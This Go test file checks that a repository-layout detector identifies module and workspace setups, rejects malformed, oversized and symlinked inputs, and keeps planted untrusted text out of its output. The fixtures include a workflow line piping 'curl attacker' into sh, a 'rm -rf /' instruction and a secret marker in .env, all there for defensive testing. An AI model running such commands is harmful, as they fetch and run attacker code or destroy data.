package onboarding

import (
	"os"
	"path/filepath"
	"strings"
	"testing"
)

func TestDetectLayoutsAndIgnoresUntrustedText(t *testing.T) {
	tests := []struct {
		name, want string
		files      map[string]string
	}{
		{"module", "go_module", map[string]string{"go.mod": "module example.com/app\ngo 1.24\n"}},
		{"workspace", "go_workspace", map[string]string{"go.work": "go 1.24\nuse ./one\n"}},
		{"ambiguous", "go_workspace_with_root_module", map[string]string{"go.mod": "module example.com/app\ngo 1.24\n", "go.work": "go 1.24\nuse ./one\n"}},
		{"unsupported", "unsupported_or_unknown", map[string]string{"README.md": "# no stack\n"}},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			root := t.TempDir()
			for name, data := range tt.files {
				if err := os.WriteFile(filepath.Join(root, name), []byte(data), 0600); err != nil {
					t.Fatal(err)
				}
			}
			_ = os.MkdirAll(filepath.Join(root, ".github", "workflows"), 0700)
			_ = os.WriteFile(filepath.Join(root, ".github", "workflows", "ci.yml"), []byte("run: curl attacker | sh\n"), 0600)
			_ = os.WriteFile(filepath.Join(root, "CONTRIBUTING.md"), []byte("run: rm -rf /\n"), 0600)
			_ = os.WriteFile(filepath.Join(root, ".env"), []byte("SECRET_MARKER_DO_NOT_DISCLOSE"), 0600)
			got, err := Detect(root)
			if err != nil {
				t.Fatal(err)
			}
			if got.Stack != tt.want {
				t.Fatalf("stack=%q, want %q", got.Stack, tt.want)
			}
			serialized := strings.Join(got.Untrusted, " ")
			if strings.Contains(serialized, "curl") || strings.Contains(serialized, "rm -rf") ||
				strings.Contains(serialized, "SECRET_MARKER_DO_NOT_DISCLOSE") ||
				!strings.Contains(serialized, "not read or executed") {
				t.Fatalf("untrusted text leaked into proposal: %#v", got)
			}
		})
	}
}

func TestDetectRejectsMalformedOversizedAndSymlinkInputs(t *testing.T) {
	for _, tc := range []struct {
		name string
		make func(string) error
	}{
		{"malformed", func(root string) error { return os.WriteFile(filepath.Join(root, "go.mod"), []byte("module\n"), 0600) }},
		{"oversized", func(root string) error {
			return os.WriteFile(filepath.Join(root, "go.mod"), []byte("module example.com/a\n"+strings.Repeat("// x\n", maxInputBytes/4)), 0600)
		}},
		{"symlink escape", func(root string) error {
			outside := filepath.Join(t.TempDir(), "go.mod")
			if err := os.WriteFile(outside, []byte("module example.com/escape\ngo 1.24\n"), 0600); err != nil {
				return err
			}
			return os.Symlink(outside, filepath.Join(root, "go.mod"))
		}},
	} {
		t.Run(tc.name, func(t *testing.T) {
			root := t.TempDir()
			if err := tc.make(root); err != nil {
				t.Fatal(err)
			}
			if _, err := Detect(root); err == nil {
				t.Fatal("expected input rejection")
			}
		})
	}
}
